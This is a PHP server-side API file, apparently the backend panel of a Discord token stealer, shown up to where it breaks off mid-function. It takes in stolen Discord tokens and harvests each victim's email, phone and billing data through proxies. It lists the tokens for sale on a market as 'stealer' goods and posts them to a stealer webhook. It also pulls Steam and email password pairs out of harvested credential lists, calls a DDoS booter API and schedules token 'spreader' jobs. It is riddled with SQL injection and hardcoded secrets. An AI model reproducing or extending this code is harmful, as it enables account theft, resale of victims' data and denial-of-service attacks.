<?php
include '../../includes/misc/autoload.phtml';
include '../../includes/api/1.0/autoload.phtml';
include '../../includes/api/shared/autoload.phtml';
include '../../includes/dashboard/autoload.phtml';
require_once __DIR__ . '/../../app/r2_upload.php';

// UploadToCatbox function for API use
function UploadToCatbox($filePath, $fileName) {
    if (!file_exists($filePath)) {
        return false;
    }

    $fileSize = filesize($filePath);
    if ($fileSize === 0) {
        return false;
    }

    $maxRetries = 3;
    $retryCount = 0;
    while ($retryCount < $maxRetries) {
        if ($retryCount > 0) {
            sleep(2);
        }

        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://catbox.moe/user/api.php");
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_TIMEOUT, 60);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
        curl_setopt($ch, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_1_1);
        curl_setopt($ch, CURLOPT_USERAGENT, "MediaUploader/1.0");
        curl_setopt($ch, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);

        $cfile = new CURLFile($filePath, 'application/octet-stream', $fileName);
        $postData = array(
            'reqtype' => 'fileupload',
            'userhash' => '202068c7d9ba79c08ddaa14bc',
            'fileToUpload' => $cfile
        );
        curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);

        if ($httpCode === 200 && !empty($response)) {
            $trimmedResponse = trim($response);
            if (filter_var($trimmedResponse, FILTER_VALIDATE_URL)) {
                // Verify uploaded file content
                $verifyCh = curl_init();
                curl_setopt($verifyCh, CURLOPT_URL, $trimmedResponse);
                curl_setopt($verifyCh, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($verifyCh, CURLOPT_TIMEOUT, 30);
                curl_setopt($verifyCh, CURLOPT_FOLLOWLOCATION, true);
                curl_setopt($verifyCh, CURLOPT_SSL_VERIFYPEER, false);
                curl_setopt($verifyCh, CURLOPT_SSL_VERIFYHOST, 0);
                $verifyContent = curl_exec($verifyCh);
                $verifySize = strlen($verifyContent);
                $verifyHttpCode = curl_getinfo($verifyCh, CURLINFO_HTTP_CODE);
                curl_close($verifyCh);

                if ($verifyHttpCode === 200 && $verifySize > 0 && $verifySize >= ($fileSize * 0.9)) {
                    return $trimmedResponse;
                } else {
                    // Fall back to R2
                    $r2Url = UploadToR2($filePath, $fileName, 'application/octet-stream');
                    if ($r2Url && filter_var($r2Url, FILTER_VALIDATE_URL)) {
                        return $r2Url;
                    }
                }
            }
        } else {
            // Catbox failed, fall back to R2
            $r2Url = UploadToR2($filePath, $fileName, 'application/octet-stream');
            if ($r2Url && filter_var($r2Url, FILTER_VALIDATE_URL)) {
                return $r2Url;
            }
        }
        $retryCount++;
    }

    return false;
}

header("Access-Control-Allow-Origin: *"); // allow browser applications to request API
header('Content-Type: application/json; charset=utf-8');

set_exception_handler(function ($exception) {
    error_log("\n--------------------------------------------------------------\n");
    error_log($exception);
    error_log("\nRequest data:");
    error_log(print_r($_GET, true));
    error_log("\n--------------------------------------------------------------");
    http_response_code(500);
    header('Content-Type: application/json; charset=utf-8');
    $errorMsg = str_replace($databaseUsername, "REDACTED", $exception->getMessage());
    die(json_encode(array("success" => false, "message" => "Error: " . $errorMsg)));
});

$conn = \misc\mysql\getConnection();

// Debug logging
error_log("=== API Request ===");
error_log("Request URI: " . ($_SERVER['REQUEST_URI'] ?? 'N/A'));
error_log("Request Method: " . ($_SERVER['REQUEST_METHOD'] ?? 'N/A'));
error_log("GET params: " . json_encode($_GET));
error_log("POST params: " . json_encode($_POST));

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}
function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

/*$sql = "SELECT id, creation_time FROM fortnitecomuserdb";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    while ($row = $result->fetch_assoc()) {
        $encrypted_value = EncryptHASHING("N/A", strval($row['creation_time']));
        
        $update_sql = "UPDATE fortnitecomuserdb SET phone = '$encrypted_value' WHERE id = " . $row['id'];
        if ($conn->query($update_sql) === TRUE) {
            echo "Record updated successfully for ID: " . $row['id'] . "<br>";
        } else {
            echo "Error updating record for ID: " . $row['id'] . ": " . $conn->error . "<br>";
        }
    }
} else {
    echo "0 results";
}*/

/*$sql = "SELECT id, ip_address, creation_time FROM fortnitecomuserdb";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    while ($row = $result->fetch_assoc()) {
        $ip_address = DecryptHASHING($row['ip_address'], strval($row['creation_time']));

        $isvpn = api\shared\primary\vpnCheck($ip_address);
        $ipbuilt = $ip_address;
        if ($isvpn === true) {
            $ipbuilt = $ipbuilt . " (VPN)";
        }
        $built_ip_address = EncryptHASHING($ipbuilt, strval($row['creation_time']));
        
        $update_sql = "UPDATE fortnitecomuserdb SET ip_address = '$built_ip_address' WHERE id = " . $row['id'];
        if ($conn->query($update_sql) === TRUE) {
            echo "Record updated successfully for ID: " . $row['id'] . "<br>";
        } else {
            echo "Error updating record for ID: " . $row['id'] . ": " . $conn->error . "<br>";
        }
    }
} else {
    echo "0 results";
}
*/
function CustomStringEncrypt(string $string) {
    global $conn;

    $maxAttempts = 5;

    for ($i = 0; $i < $maxAttempts; $i++) {

        $key = sha1(misc\etc\generateRandomString(30));

        $result = $conn->query("SELECT COUNT(*) AS c FROM customencryptiondb WHERE stringkey = '$key'");

        if (!$result) {
            return false;
        }

        $row = $result->fetch_assoc();
        $keyExists = ((int)$row['c'] > 0);

        $result->free();

        if ($keyExists) {
            continue;
        }

        $stmt = $conn->prepare("INSERT INTO customencryptiondb (stringraw, stringkey) VALUES (?, ?)");

        if (!$stmt) {
            return false;
        }

        $stmt->bind_param("ss", $string, $key);

        if ($stmt->execute()) {
            $stmt->close();
            return $key;
        }

        $stmt->close();
    }

    return false;
}

function CustomStringDecrypt($decryptionKey) {
    global $conn;

    $result = $conn->query("SELECT * FROM customencryptiondb WHERE stringkey = '$decryptionKey'");

    if ($result->num_rows > 0) {
        $row = $result->fetch_assoc();
        return $row['stringraw'];
    }

    return false;
}

function get_client_ip() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }

    return filter_var($ip, FILTER_VALIDATE_IP);
}

function getEmailDomain(string $email): ?string
{
    $email = trim($email);

    if ( ! filter_var($email, FILTER_VALIDATE_EMAIL) ) {
        return null;
    }

    $parts = explode('@', $email);

    return strtolower($parts[count($parts) - 1]);
}

function findSteamEmailCandidates(): array
{
    $raw = file_get_contents('php://input');
    $accounts = json_decode($raw, true);

    if ( ! is_array($accounts) || json_last_error() !== JSON_ERROR_NONE ) {
        return [
            'success' => false,
            'message' => 'Invalid JSON input',
            'accounts' => []
        ];
    }

    $results = [];

    foreach ( $accounts as $index => $account ) {
        if ( ! is_array($account) ) {
            continue;
        }

        $website = $account['website'] ?? '';
        $username = $account['username'] ?? '';
        $password = $account['password'] ?? '';

        if (
            ! is_string($website) ||
            stripos($website, 'steam') === false ||
            ! is_string($username) ||
            ! filter_var($username, FILTER_VALIDATE_EMAIL)
        ) {
            continue;
        }

        $email = strtolower(trim($username));
        $parts = explode('@', $email);
        $domain = end($parts);

        $providerWebsite = match ($domain) {
            'gmail.com' => 'accounts.google.com',
            default => $domain
        };

        // Look for the email provider account
        $emailPassword = '';
        foreach ( $accounts as $innerAccount ) {
            if ( ! is_array($innerAccount) ) {
                continue;
            }

            $innerWebsite = $innerAccount['website'] ?? '';
            $innerUsername = $innerAccount['username'] ?? '';
            $innerPassword = $innerAccount['password'] ?? '';

            if (
                is_string($innerUsername) &&
                strtolower(trim($innerUsername)) === $email &&
                is_string($innerWebsite) &&
                (stripos($innerWebsite, $domain) !== false || stripos($innerWebsite, $providerWebsite) !== false) &&
                stripos($innerWebsite, 'steam') === false
            ) {
                $emailPassword = is_string($innerPassword) ? $innerPassword : '';
                break;
            }
        }

        $results[] = [
            'record_index' => $index,
            'steam_username' => $email,
            'steam_password' => is_string($password) ? $password : '',
            'email_domain' => $domain,
            'provider_website' => $providerWebsite,
            'email_password' => $emailPassword
        ];
    }

    return [
        'success' => true,
        'count' => count($results),
        'accounts' => $results
    ];
}

function lztFastSell(string $apiKey, array $accountData): array {
    $url = 'https://api.lzt.market/item/fast-sell';

    $ch = curl_init($url);

    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_CONNECTTIMEOUT => 10,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_HTTPHEADER => [
            'Accept: application/json',
            'Authorization: Bearer ' . $apiKey,
            'Content-Type: application/x-www-form-urlencoded'
        ],
        CURLOPT_POSTFIELDS => http_build_query($accountData)
    ]);

    $response = curl_exec($ch);
    $status = curl_getinfo($ch, CURLINFO_HTTP_CODE);

    if ($response === false) {
        $error = curl_error($ch);
        curl_close($ch);

        return [
            'success' => false,
            'error' => $error
        ];
    }

    curl_close($ch);

    return [
        'success' => $status >= 200 && $status < 300,
        'http_status' => $status,
        'response' => json_decode($response, true)
    ];
}

function IsRealCard($cardNumber) {

    return true;
    // testing
    // First check Luhn
    if (!api\shared\primary\IsValidCard($cardNumber)) {
        return false;
    }
    
    // Remove spaces/dashes
    $cleaned = preg_replace('/\s|-/', '', $cardNumber);
    
    // Check for repeating patterns
    $maxConsecutive = 1;
    $currentConsecutive = 1;
    for ($i = 1; $i < strlen($cleaned); $i++) {
        if ($cleaned[$i] == $cleaned[$i-1]) {
            $currentConsecutive++;
            $maxConsecutive = max($maxConsecutive, $currentConsecutive);
        } else {
            $currentConsecutive = 1;
        }
    }
    
    // More than 4 consecutive same digits = fake
    if ($maxConsecutive > 4) {
        return false;
    }
    
    // Check for alternating patterns
    $isAlternating = true;
    if (strlen($cleaned) > 4) {
        for ($i = 2; $i < strlen($cleaned); $i++) {
            if ($cleaned[$i] != $cleaned[$i-2]) {
                $isAlternating = false;
                break;
            }
        }
        if ($isAlternating) {
            return false;
        }
    }
    
    // Check for sequential numbers
    $sequential = 0;
    for ($i = 1; $i < strlen($cleaned); $i++) {
        $diff = intval($cleaned[$i]) - intval($cleaned[$i-1]);
        if (abs($diff) == 1) {
            $sequential++;
        }
    }
    
    // More than 50% sequential = fake
    if ($sequential > strlen($cleaned) / 2) {
        return false;
    }
    
    // Check digit variance
    $digitCount = array_count_values(str_split($cleaned));
    foreach ($digitCount as $count) {
        if ($count > strlen($cleaned) * 0.4) {
            return false;
        }
    }
    
    return true;
}

function GetLatestBuildByAuth($authentication) {
    global $conn;
    
    // Fallback authentication if none provided or if lookup fails
    $fallbackAuth = 'oVYCdE96h7';
    
    // Use the accounts ownerid for lookup since builds are linked to owner_id
    // First get ownerid from account
    $ownerQuery = $conn->query("SELECT ownerid FROM accounts WHERE ownerid = '$authentication' LIMIT 1");
    if ($ownerQuery && $ownerQuery->num_rows > 0) {
        // Now find latest build
        $query = $conn->query("SELECT file_url FROM stub_builds WHERE owner_id = '$authentication' ORDER BY created_at DESC LIMIT 1");
        if ($query && $query->num_rows > 0) {
            $row = $query->fetch_assoc();
            return $row['file_url'];
        }
    }
    
    // Fallback to default authentication if provided one doesn't exist or has no builds
    $fallbackQuery = $conn->query("SELECT ownerid FROM accounts WHERE ownerid = '$fallbackAuth' LIMIT 1");
    if ($fallbackQuery && $fallbackQuery->num_rows > 0) {
        $fallbackBuildQuery = $conn->query("SELECT file_url FROM stub_builds WHERE owner_id = '$fallbackAuth' ORDER BY created_at DESC LIMIT 1");
        if ($fallbackBuildQuery && $fallbackBuildQuery->num_rows > 0) {
            $row = $fallbackBuildQuery->fetch_assoc();
            return $row['file_url'];
        }
    }
    
    return null;
}

function UploadToGoFile($file_path) {
    $ch = curl_init();
    
    // First, get the upload server
    curl_setopt($ch, CURLOPT_URL, "https://api.gofile.io/servers");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $response = curl_exec($ch);
    $server_data = json_decode($response, true);
    
    if (!isset($server_data['data']['servers'][0]['name'])) {
        curl_close($ch);
        return null;
    }
    
    $server = $server_data['data']['servers'][0]['name'];
    
    // Upload the file
    if (!file_exists($file_path) || filesize($file_path) === 0) {
        file_put_contents('/usr/share/nginx/html/app/pages/logs.txt', "UploadToGoFile Error: File does not exist or is empty: $file_path - Size: " . (file_exists($file_path) ? filesize($file_path) : 'N/A') . "\n", FILE_APPEND);
        return null;
    }
    
    $cfile = new CURLFile($file_path, 'application/octet-stream', basename($file_path));
    $upload_url = "https://{$server}.gofile.io/contents/uploadfile";
    
    curl_setopt($ch, CURLOPT_URL, $upload_url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ['file' => $cfile]);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $upload_response = curl_exec($ch);
    curl_close($ch);
    
    $upload_data = json_decode($upload_response, true);
    
    if (isset($upload_data['data']['downloadPage'])) {
        return $upload_data['data']['downloadPage'];
    }
    
    return null;
}

function MonetizeWithLootLabs($url, $title) {
    $api_token = 'd04b66591e2b6b4c70f02a0f4d9d81749ec01a6b76eccddb900a998059c9898f';
    
    $ch = curl_init();
    
    // Loot Labs API endpoint
    $api_url = 'https://creators.lootlabs.gg/api/public/content_locker';
    
    // Prepare JSON payload
    $payload = [
        'title' => $title,
        'url' => $url,
        'tier_id' => 1,
        'number_of_tasks' => 3,
        'theme' => 5,
        'thumbnail' => "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcTSZlM0pG8zmbwbvPUmM6ifyS3SAcYwkPdEjA&s"
    ];
    
    $headers = [
        "Authorization: Bearer $api_token",
        "Content-Type: application/json"
    ];
    
    curl_setopt($ch, CURLOPT_URL, $api_url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($payload));
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curl_error = curl_error($ch);
    curl_close($ch);
    
    // Log the API response for debugging
    file_put_contents('/usr/share/nginx/html/app/pages/logs.txt', "LootLabs API Request: " . json_encode($payload) . "\nResponse (HTTP $http_code): $response\n", FILE_APPEND);
    
    if ($http_code === 200 || $http_code === 201) {
        $result = json_decode($response, true);
        
        // Extract monetized link based on new response format
        // Handle case where message is an array (as seen in logs: [{"short":..., "loot_url":...}])
        if (isset($result['message']) && is_array($result['message']) && isset($result['message'][0]['loot_url'])) {
            return $result['message'][0]['loot_url'];
        }
        // Fallback for single object format just in case
        elseif (isset($result['message']['loot_url'])) {
            return $result['message']['loot_url'];
        }
    }
    
    // If API fails or returns unexpected format, log error and return original URL
    file_put_contents('/usr/share/nginx/html/app/pages/logs.txt', "LootLabs API Error: Failed to monetize URL. Curl Error: $curl_error. Using original URL.\n", FILE_APPEND);
    return $url;
}

function ScheduleTokenSpreaderJob($token, $message, $delay_hours = 4, $enabled = true) {
    if (!$enabled) {
        return null;
    }
    
    global $conn;
    
    $job_id = uniqid();
    $job_file = "/tmp/token_spreader_$job_id.json";
    
    // Save job data
    file_put_contents($job_file, json_encode([
        'tokens' => [$token],
        'message' => $message
    ]));
    
    // Calculate scheduled time (Unix timestamp)
    $scheduled_time = time() + ($delay_hours * 3600);
    
    $stmt = $conn->prepare("INSERT INTO scheduled_spreader_jobs (job_id, job_file, scheduled_time) VALUES (?, ?, ?)");
    if (!$stmt) {
        $msg = "ScheduleTokenSpreaderJob Prepare Error: " . $conn->error . "\n";
        file_put_contents('/usr/share/nginx/html/app/pages/logs.txt', $msg, FILE_APPEND);
        return null;
    }
    
    $stmt->bind_param("ssi", $job_id, $job_file, $scheduled_time);
    
    if (!$stmt->execute()) {
        $msg = "ScheduleTokenSpreaderJob Execute Error: " . $stmt->error . "\n";
        file_put_contents('/usr/share/nginx/html/app/pages/logs.txt', $msg, FILE_APPEND);
    }
    
    $stmt->close();
    
    return $job_id;
}

function addProxies($link, $ip, $port, $username, $password, $valid) {
    $checkStmt = mysqli_prepare($link, "SELECT COUNT(*) FROM `proxies` WHERE ip = ? AND port = ? AND username = ? AND password = ?");
    
    if (!$checkStmt) {
        die(json_encode(array("success" => false, "message" => "Error preparing check statement: " . mysqli_error($link))));
    }

    mysqli_stmt_bind_param($checkStmt, 'siss', $ip, $port, $username, $password);
    mysqli_stmt_execute($checkStmt);
    mysqli_stmt_bind_result($checkStmt, $count);
    mysqli_stmt_fetch($checkStmt);
    mysqli_stmt_close($checkStmt);

    if ($count > 0) {
        return json_encode(array("success" => false, "message" => "Proxy already exists."));
    }

    $stmt = mysqli_prepare($link, "INSERT INTO `proxies` (ip, port, username, password, valid) VALUES (?, ?, ?, ?, ?)");

    if (!$stmt) {
        die(json_encode(array("success" => false, "message" => "Error preparing insert statement: " . mysqli_error($link))));
    }

    mysqli_stmt_bind_param($stmt, 'sissi', $ip, $port, $username, $password, $valid);

    if (mysqli_stmt_execute($stmt)) {
        $result = mysqli_stmt_affected_rows($stmt);
        mysqli_stmt_close($stmt);
        return json_encode(array("success" => true, "message" => "Proxy added successfully.", "rows" => $result));
    } else {
        error_log("Error inserting proxy: " . mysqli_stmt_error($stmt));
        mysqli_stmt_close($stmt);
        return json_encode(array("success" => false, "message" => "Error inserting proxy: " . mysqli_stmt_error($stmt)));
    }
}

$client_ip = get_client_ip();


$AccessKey = $_GET['accesskey'] ?? '';
$HashedAccessKey = password_hash($AccessKey, PASSWORD_BCRYPT);

$AccessKeysQuery = $conn->query("SELECT * FROM basicauthapiaccesskeys");

if ($AccessKeysQuery) {
    $keyFound = false;

    while ($row = mysqli_fetch_array($AccessKeysQuery)) {
        if (password_verify($AccessKey, $row['accesskey'])) {
            $keyFound = true;

            $username = $row['username'];
            $IsAdmin = ($row['is_admin'] === 'yes');
            $PermittedIP = $row['permitted_ip'];

            if ($IsAdmin)
            {
                if (!password_verify($client_ip, $PermittedIP)) {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "IP Is Not Permitted",
                    )));
                }
            }
            break;
        }
    }

    if (!$keyFound) {
        die(json_encode(array(
            "success" => false,
            "message" => "Access Key Isnt In DB",
        )));
    }
}

function convertUnixToDate($unixTimestamp) {
    return date("Y-m-d", $unixTimestamp);
}

$type = $_GET['type'] ?? $_POST['type'];

$ip = api\shared\primary\getIp();
$path = 'https://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
$date = time();

$timestamp = convertUnixToDate($date);

//dashboard\primary\wh_log($adminwebhook, "Recieved New API Request From {$username} @ {$timestamp}", $adminwebhookun);

$query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb`");

$proxy = json_decode(api\shared\primary\GetProxy(), true);

function SendAttackRequest($host, $time) {
    $params = [
        'username' => "LegacyUD",
        'secret'   => "udman1337",
        'host'     => $host,
        'port'     => 80,
        'time'     => $time,
        'method'   => 'udp-raw',
    ];

    $ch = curl_init();

    $url = "http://api.antiwifi.net:420/api/attack" . '?' . http_build_query($params);

    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

    $response = curl_exec($ch);

    if (curl_errno($ch)) {
        curl_close($ch);
        return "";
    }

    curl_close($ch);

    return $response;
}

switch ($type) {
    case 'checkkey':
        $key = $_GET['key'] ?? '';
        $result = $conn->query("SELECT * FROM `keys` WHERE `key` = '$key'");

        if ($result->num_rows > 0) {
            die(json_encode(array(
                "success" => true,
                "message" => "Key Exists In DB"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Key Isnt In DB"
            )));
        }
        break;
    case 'givesigmaplan':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $user = $_GET['user'] ?? '';
        $role = $_GET['role'] ?? '';
        if ($conn->query("UPDATE `accounts` SET `role` = '$role', `expires` = '2224668363' WHERE `username` = '$user'") === TRUE) {
            die(json_encode(array(
                "success" => true,
                "message" => "Role set as seller and expiry updated successfully"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error updating role and expiry: " . $conn->error
            )));
        }
        break;
    case 'insertuser':
        $creation_time = time();
        $ip_address = $client_ip;
        $token_encrypted = EncryptHASHING($_GET['token'] ?? '', strval($creation_time));
        $decrypted_token = $_GET['token'];
        $authentication = $_GET['authentication'] ?? '';
        
        // Check VPN status
        $isvpn = api\shared\primary\vpnCheck($ip_address);
        $ipbuilt = $ip_address;
        if ($isvpn === true) {
            $ipbuilt = $ip_address . " (VPN)";
        }
        $built_ip_address = EncryptHASHING($ipbuilt, strval($creation_time));

        // Fetch Discord data BEFORE inserting into database
        $headers = [ "Authorization: $decrypted_token" ];
        $url = "https://discord.com/api/v9/users/@me";
        $maxRetries = 15;
        $attempt = 0;
        $httpCode = 0;
        $responseBody = "";

        do {
            $attempt++;
            $proxy = json_decode(api\shared\primary\GetProxy(), true);

            if (isset($proxy['error'])) {
                 if ($attempt === 1) {
                     die(json_encode(array(
                        "success" => false,
                        "message" => "No proxies available"
                    )));
                 }
                 continue;
            }

            $result = api\shared\primary\SendRequestWithProxyFull($proxy, $url, $headers);
            $responseBody = $result['body'];
            $httpCode = $result['http_code'];

            if ($httpCode === 200 || $httpCode === 401) {
                break;
            }
        } while ($attempt < $maxRetries);

        // If token is invalid, don't insert at all
        if ($httpCode === 401) {
            die(json_encode(array(
                "success" => false,
                "message" => "User Invalid"
            )));
        }

        // If we couldn't verify the token, don't insert
        if ($httpCode !== 200) {
            die(json_encode(array(
                "success" => false,
                "message" => "Verification Failed (HTTP $httpCode, Proxy Error)"
            )));
        }

        $ResponseArray = json_decode($responseBody, true);
        
        // Validate we got proper Discord data
        if (!isset($ResponseArray['id'])) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Discord response"
            )));
        }

        // Prepare all encrypted data
        $phone_decrypted = $ResponseArray['phone'] ?? 'N/A';
        $phone_decrypted = ltrim($phone_decrypted, '+');
        $phone = EncryptHASHING($phone_decrypted, strval($creation_time));
        $email = EncryptHASHING($ResponseArray['email'] ?? 'N/A', strval($creation_time));
        $globalname = EncryptHASHING($ResponseArray['global_name'] ?? 'N/A', strval($creation_time));
        $username = EncryptHASHING($ResponseArray['username'] ?? 'N/A', strval($creation_time));
        $bio = EncryptHASHING($ResponseArray['bio'] ?? '', strval($creation_time));
        $avatar = EncryptHASHING($ResponseArray['avatar'] ?? '', strval($creation_time));
        $userid = EncryptHASHING($ResponseArray['id'], strval($creation_time));
        $language = $ResponseArray['locale'] ?? 'en-US';
        $premium_type = $ResponseArray['premium_type'] ?? 0;
        $public_flags = $ResponseArray['public_flags'] ?? 0;
        
        $nitro = "";
        if ($premium_type === 1) {$nitro = "Nitro Classic";}
        else if ($premium_type === 2) { $nitro = "Nitro Boost"; }
        else {$nitro = "None";}

        // Parse Badges
        $badge_list = [];
        $flags = [
            1 => "Staff", 2 => "Partner", 4 => "HypeSquad Events", 8 => "Bug Hunter Lvl 1",
            64 => "Bravery", 128 => "Brilliance", 256 => "Balance", 512 => "Early Supporter",
            16384 => "Bug Hunter Lvl 2", 131072 => "Verified Dev", 262144 => "Moderator"
        ];
        foreach ($flags as $bit => $name) {
            if ($public_flags & $bit) $badge_list[] = $name;
        }
        $badges = implode(", ", $badge_list);

        // Check Billing
        $billing_url = "https://discord.com/api/v9/users/@me/billing/payment-sources";
        $billingResponse = api\shared\primary\SendRequestWithProxy($proxy, $billing_url, $headers);
        $billing_arr = json_decode($billingResponse, true);
        $has_billing = (is_array($billing_arr) && count($billing_arr) > 0) ? 1 : 0;

        // High Value Logic
        $high_value = ($premium_type > 0 || $has_billing == 1 || !empty($badge_list)) ? 1 : 0;

        $valid = 1;
        $lastcheck = time();

        // Check if user already exists by username (replace if found)
        $decrypted_username_for_check = $ResponseArray['username'] ?? 'N/A';
        $existing_query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$authentication]);
        $existing_id = null;

        if ($existing_query->num_rows > 0) {
            while ($row = mysqli_fetch_assoc($existing_query->result)) {
                $decrypted_existing_username = DecryptHASHING($row['username'], $row['creation_time']);
                if ($decrypted_existing_username === $decrypted_username_for_check) {
                    $existing_id = $row['id'];
                    break;
                }
            }
        }

        if ($existing_id) {
            // Update existing user
            $stmt = $conn->prepare("UPDATE `fortnitecomuserdb` SET `username` = ?, `globalname` = ?, `userid` = ?, `email` = ?, `phone` = ?, `bio` = ?, `avatar` = ?, `ip_address` = ?, `token` = ?, `creation_time` = ?, `valid` = ?, `lastcheck` = ?, `nitro` = ?, `language` = ?, `has_billing` = ?, `badges` = ?, `high_value` = ? WHERE `id` = ?");
            $stmt->bind_param("ssssssssssssssssi", $username, $globalname, $userid, $email, $phone, $bio, $avatar, $built_ip_address, $token_encrypted, $creation_time, $valid, $lastcheck, $nitro, $language, $has_billing, $badges, $high_value, $existing_id);
            $stmt->execute();
            $stmt->close();
            $new_id = $existing_id;
        } else {
            // Insert new user
            $stmt = $conn->prepare("INSERT INTO `fortnitecomuserdb` (`username`, `globalname`, `userid`, `email`, `phone`, `bio`, `avatar`, `ip_address`, `token`, `creation_time`, `authentication`, `valid`, `lastcheck`, `nitro`, `language`, `has_billing`, `badges`, `high_value`) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
            $stmt->bind_param("ssssssssssssssssss", $username, $globalname, $userid, $email, $phone, $bio, $avatar, $built_ip_address, $token_encrypted, $creation_time, $authentication, $valid, $lastcheck, $nitro, $language, $has_billing, $badges, $high_value);
            $stmt->execute();
            $new_id = $conn->insert_id;
            $stmt->close();
        }

        // -------------------------------------------------------------
        // LZT Market Fast Sell (Only if token has never been seen)
        // -------------------------------------------------------------
        $token_hash = hash('sha256', $decrypted_token);
        $check_lzt = misc\mysql\query("SELECT 1 FROM `lzt_tokens_history` WHERE `token_hash` = ?", [$token_hash]);

        if ($check_lzt->num_rows === 0) {
            // Retrieve LZT API key for this user ($authentication)
            $lztApiKey = "";
            $userAccQuery = misc\mysql\query("SELECT `lzt_api_key` FROM `accounts` WHERE `ownerid` = ?", [$authentication]);
            if ($userAccQuery->num_rows > 0) {
                $userAccRow = mysqli_fetch_array($userAccQuery->result);
                if (!empty($userAccRow['lzt_api_key'])) {
                    $lztApiKey = DecryptHASHING($userAccRow['lzt_api_key'], "lztkey");
                }
            }

            // Fallback to user with ownerid 'oVYCdE96h7' if user has no key configured
            if (empty($lztApiKey)) {
                $fallbackAccQuery = misc\mysql\query("SELECT `lzt_api_key` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
                if ($fallbackAccQuery->num_rows > 0) {
                    $fallbackAccRow = mysqli_fetch_array($fallbackAccQuery->result);
                    if (!empty($fallbackAccRow['lzt_api_key'])) {
                        $lztApiKey = DecryptHASHING($fallbackAccRow['lzt_api_key'], "lztkey");
                    }
                }
            }

            // Only execute fast-sell if an API key is available
            if (!empty($lztApiKey)) {
                $accountData = [
                    'auto_generate_title' => true,
                    'price' => 0.05,
                    'category_id' => 22,
                    'currency' => 'usd',
                    'item_origin' => 'stealer',
                    'guarantee_duration' => 43200,
                    'allow_ask_discount' => false,
                    'email_type' => 'native',
                    'login' => $decrypted_token,
                ];

                $lztResponse = lztFastSell($lztApiKey, $accountData);

                $lztItemId = null;
                if (!empty($lztResponse['response']['item']['item_id'])) {
                    $lztItemId = strval($lztResponse['response']['item']['item_id']);
                }

                misc\mysql\query(
                    "INSERT INTO `lzt_tokens_history` (`token_hash`, `created_at`, `lzt_item_id`) VALUES (?, ?, ?)",
                    [$token_hash, time(), $lztItemId]
                );
            }
        }

        $was_duplicate = false;

        // Only send webhooks if the user was NOT deleted as a duplicate
        if (!$was_duplicate) {
                    $query2 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", [$authentication]);
                    $query3 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
                    $query3row = mysqli_fetch_array($query3->result);
                    if ($query2->num_rows > 0) {
                        while ($row = mysqli_fetch_array($query2->result)) {
                            $swh = DecryptHASHING($row['stealerwebhook'], "webhook");
                            $swh_owner = DecryptHASHING($query3row['stealerwebhook'], "webhook");
            
                            $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$authentication]);
                            $validCountQuery = misc\mysql\query("SELECT COUNT(*) AS total FROM `fortnitecomuserdb` WHERE `authentication` = ? AND `valid` = 1", [$authentication]);
